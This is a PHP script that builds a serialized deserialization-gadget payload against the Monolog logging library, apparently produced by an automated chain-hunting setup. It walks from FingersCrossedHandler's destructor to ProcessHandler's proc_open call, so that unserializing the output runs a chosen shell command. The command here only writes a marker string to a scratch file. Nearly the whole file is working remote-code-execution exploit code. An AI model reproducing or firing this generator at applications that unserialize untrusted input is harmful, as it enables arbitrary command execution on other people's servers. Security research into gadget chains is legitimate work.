<?php
/**
 * PHP deserialization-chain payload generator
 * project: monolog  chain: rce-1
 * chain: Handler::__destruct` Handler.php:38 on `FingersCrossedHandler → FingersCrossedHandler::close` FingersCrossedHandler.php:149 → `flushBuffer` :176 → `ProcessHandler::handleBatch` (Handler.php:27) → `AbstractProcessingHandler::handle` :32 → `ProcessHandler::write` :87 → `startProcess` :113 → proc_open(
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-1.php > payload.ser
 */

namespace Monolog\Handler {
#[\AllowDynamicProperties]
class FingersCrossedHandler {
    public $handler;
    public $activationStrategy;
    public $buffering;
    public $bufferSize;
    public $buffer;
    public $stopBuffering;
    public $passthruLevel;
    public $bubble;
    public $processors;
}

#[\AllowDynamicProperties]
class ProcessHandler {
    public $process;
    public $command;
    public $cwd;
    public $pipes;
    public $timeout;
    public $level;
    public $bubble;
    public $processors;
}
}

namespace Monolog\Handler\FingersCrossed {
#[\AllowDynamicProperties]
class ErrorLevelActivationStrategy {
    public $actionLevel;
}
}

namespace Monolog {
#[\AllowDynamicProperties]
class LogRecord {
    public $datetime;
    public $channel;
    public $level;
    public $message;
    public $context;
    public $extra;
    public $formatted;
}

enum Level {
    // enum stub (real enum wins once loaded via bootstrap)
    case Debug; case Warning; case Emergency;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/monolog/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        $n += 3; // DateTime/DateTimeImmutable fragment always has 3 property values (date/timezone_type/timezone)
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if ($cn !== 'DateTimeZone' && method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Monolog\\Handler\\FingersCrossedHandler'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00handler", "\x00*\x00activationStrategy", "\x00*\x00buffering", "\x00*\x00bufferSize", "\x00*\x00buffer", "\x00*\x00stopBuffering", "\x00*\x00passthruLevel", "\x00*\x00bubble", "\x00*\x00processors"];
$v2 = (new \ReflectionClass('Monolog\\Handler\\ProcessHandler'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00Monolog\\Handler\\ProcessHandler\x00process", "\x00Monolog\\Handler\\ProcessHandler\x00command", "\x00Monolog\\Handler\\ProcessHandler\x00cwd", "\x00Monolog\\Handler\\ProcessHandler\x00pipes", "\x00Monolog\\Handler\\ProcessHandler\x00timeout", "\x00*\x00level", "\x00*\x00bubble", "\x00*\x00processors"];
setp($v2, "process", null);
setp($v2, "command", "printf HUNT_RCE_monolog_exh_r1 > /data/phpggc-hunt/projects/monolog/exh/scratch/rce-1/rce-1.out");
setp($v2, "cwd", null);
setp($v2, "pipes", []);
setp($v2, "timeout", 1.0);
setp($v2, "level", enum_of(\Monolog\Level::Debug));
setp($v2, "bubble", true);
setp($v2, "processors", []);
setp($v1, "handler", $v2);
$v11 = (new \ReflectionClass('Monolog\\Handler\\FingersCrossed\\ErrorLevelActivationStrategy'))->newInstanceWithoutConstructor();
$v11->__props = ["\x00Monolog\\Handler\\FingersCrossed\\ErrorLevelActivationStrategy\x00actionLevel"];
setp($v11, "actionLevel", enum_of(\Monolog\Level::Warning));
setp($v1, "activationStrategy", $v11);
setp($v1, "buffering", true);
setp($v1, "bufferSize", 0);
$v16 = (new \ReflectionClass('Monolog\\LogRecord'))->newInstanceWithoutConstructor();
$v16->__props = ["datetime", "channel", "level", "message", "context", "extra", "formatted"];
$v17 = new DT("O:17:\"DateTimeImmutable\":3:{s:4:\"date\";s:26:\"2026-01-02 03:04:05.000000\";s:13:\"timezone_type\";i:3;s:8:\"timezone\";s:3:\"UTC\";}");
setp($v16, "datetime", $v17);
setp($v16, "channel", "hunt");
setp($v16, "level", enum_of(\Monolog\Level::Emergency));
setp($v16, "message", "HUNT_RCE_monolog_exh_r1");
setp($v16, "context", []);
setp($v16, "extra", []);
setp($v16, "formatted", null);
setp($v1, "buffer", [0 => $v16]);
setp($v1, "stopBuffering", true);
setp($v1, "passthruLevel", enum_of(\Monolog\Level::Debug));
setp($v1, "bubble", true);
setp($v1, "processors", []);

echo hunt_ws($v1);
}
